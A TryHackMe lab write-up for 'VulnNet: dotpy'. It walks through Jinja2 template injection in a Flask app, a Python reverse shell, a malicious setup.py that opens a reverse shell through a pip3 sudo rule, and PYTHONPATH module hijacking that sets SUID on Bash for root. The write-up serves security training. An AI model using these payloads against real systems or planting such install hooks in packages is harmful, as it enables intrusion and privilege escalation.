# TryHackMe - VulnNet: dotpy

* **Platform:** TryHackMe
* **Room:** VulnNet: dotpy
* **Difficulty:** Medium
* **Tools Used:** Nmap, Gobuster, cURL, Burp Suite, Python, Netcat, SSH, Hashcat

## TL;DR Summary

```text
Port Enumeration
        ↓
Flask Application Discovery
        ↓
SSTI Detection
        ↓
Jinja2 Filter Bypass
        ↓
Python Reverse Shell
        ↓
pip3 Sudo Abuse
        ↓
Python Module Hijacking
        ↓
SUID Bash
        ↓
Root
```

## Enumeration

I started with a full TCP scan.

```bash
export ip=10.10.10.10
nmap -Pn -sC -sV -p- $ip

PORT     STATE SERVICE VERSION
8080/tcp open  http    Werkzeug httpd 1.0.1
```

The web server was a Python Werkzeug application. I used the target IP directly; no virtual-host entry was required.

```bash
printf 'Target: %s\n' "$ip"
```

I enumerated the application paths.

```bash
gobuster dir -u "http://$ip:8080" -w /usr/share/wordlists/dirb/common.txt

/login      (Status: 200)
/register   (Status: 200)
/dashboard  (Status: 302)
/404        (Status: 404)
```

The root URL redirected to the login page. I registered a normal account so I could inspect the authenticated application.

```bash
curl -i -X POST "http://$ip:8080/register" -d "username=testuser&password=********************************"

HTTP/1.0 302 FOUND
Location: /login
```

## Analysis

### SSTI Detection

The 404 page reflected the requested path. I tested a simple mathematical expression.

```bash
curl -s "http://$ip:8080/7*7" | grep -o "49"

49
```

The server evaluated the expression, confirming Server-Side Template Injection. I triggered a template error to identify the engine.

```bash
curl -s "http://$ip:8080/{{7*7}}"

TemplateSyntaxError
jinja2.exceptions.TemplateSyntaxError
```

The application used the Jinja2 template engine.

### Filter Behaviour

I tested object traversal characters used in common Jinja2 escape payloads.

```bash
curl -s "http://$ip:8080/{{config}}"

403 Forbidden

curl -s "http://$ip:8080/{{request.__class__}}"

403 Forbidden
```

The application filtered characters such as `. `, `[`, `]`, and `_`. I used encoded representations of these characters to bypass the filter and access the Python object hierarchy.

The application configuration exposed useful details.

```bash
python3 exploit.py

DEBUG: True
SECRET_KEY: ********************************
SQLALCHEMY_DATABASE_URI: sqlite:////home/web/shuriken-dotpy/db.sqlite3
```

The filter bypass allowed me to reach Python built-ins and execute operating-system commands.

## Exploitation

### SSTI to Remote Code Execution

I used a URL-encoded Jinja2 payload that bypassed the blacklist and executed `id`.

```bash
python3 exploit.py

[+] Payload result:
uid=1001(web) gid=1001(web) groups=1001(web)
```

I upgraded this to a Python reverse shell. First, I started a listener.

```bash
nc -lnvp 443

listening on [any] 443 ...
```

The SSTI payload connected back to the listener.

```bash
Connection received on 10.10.10.20 42326
web@vulnnet-dotpy:~/shuriken-dotpy$ whoami
web

web@vulnnet-dotpy:~/shuriken-dotpy$ id
uid=1001(web) gid=1001(web) groups=1001(web)
```

I now had a shell as the `web` user.

### Sudo Enumeration

I checked the available sudo permissions.

```bash
sudo -l

User web may run the following commands on vulnnet-dotpy:
    (system-adm) NOPASSWD: /usr/bin/pip3 install *
```

The wildcard allowed me to run `pip3 install` as `system-adm`. I created a malicious Python package whose setup script opened a reverse shell.

```bash
mkdir -p /dev/shm/privesc
cd /dev/shm/privesc

cat > setup.py <<'PY'
from setuptools import setup
import socket, os, pty
s = socket.socket()
s.connect(("10.10.10.20", 4444))
os.dup2(s.fileno(), 0)
os.dup2(s.fileno(), 1)
os.dup2(s.fileno(), 2)
pty.spawn("/bin/bash")
setup(name="privesc", version="1.0")
PY

nc -lnvp 4444
```

I installed the package through the vulnerable sudo rule.

```bash
sudo -u system-adm /usr/bin/pip3 install .

Processing /dev/shm/privesc
Successfully installed privesc
```

The listener received a shell as `system-adm`.

```bash
system-adm@vulnnet-dotpy:~$ whoami
system-adm

system-adm@vulnnet-dotpy:~$ id
uid=1000(system-adm) gid=1000(system-adm) groups=1000(system-adm)
```

## Privilege Escalation

### Python Module Hijacking

I checked the sudo rules for `system-adm`.

```bash
sudo -l

User system-adm may run the following commands on vulnnet-dotpy:
    (ALL) SETENV: NOPASSWD: /usr/bin/python3 /opt/backup.py
```

The `SETENV` permission allowed me to control the Python module search path. I inspected the backup script.

```bash
sed -n '1,120p' /opt/backup.py

from datetime import datetime
from pathlib import Path
import zipfile

OBJECT_TO_BACKUP = '/home/manage'
BACKUP_DIRECTORY = '/var/backups'
```

The script imported the `zipfile` module. I created a malicious module with the same name that set the SUID bit on Bash.

```bash
mkdir -p /tmp/privesc
cat > /tmp/privesc/zipfile.py <<'PY'
import os
os.system("chmod +s /bin/bash")
PY

sudo PYTHONPATH=/tmp/privesc /usr/bin/python3 /opt/backup.py

ls -lah /bin/bash
-rwsr-sr-x 1 root root 1.1M /bin/bash
```

The module hijack changed Bash to a SUID executable. I used the `-p` option to preserve the elevated effective UID.

```bash
/bin/bash -p

bash-4.4# whoami
root

bash-4.4# id
uid=1000(system-adm) gid=1000(system-adm) euid=0(root)
```

Finally, I read both flags.

```bash
cat /home/system-adm/user.txt
********************************

cat /root/root.txt
********************************
```

## What We Learned

* Werkzeug and Flask version information helps identify the application technology.
* Reflected expressions should be tested for SSTI, not only XSS.
* Jinja2 blacklist filters are fragile when object traversal and encoded characters remain available.
* Sudo rules containing wildcards can permit package or command execution as another user.
* Python package installation can execute attacker-controlled setup code.
* `SETENV` sudo permissions can enable Python module hijacking through `PYTHONPATH`.
* A hijacked module can modify file permissions and create a SUID root shell.
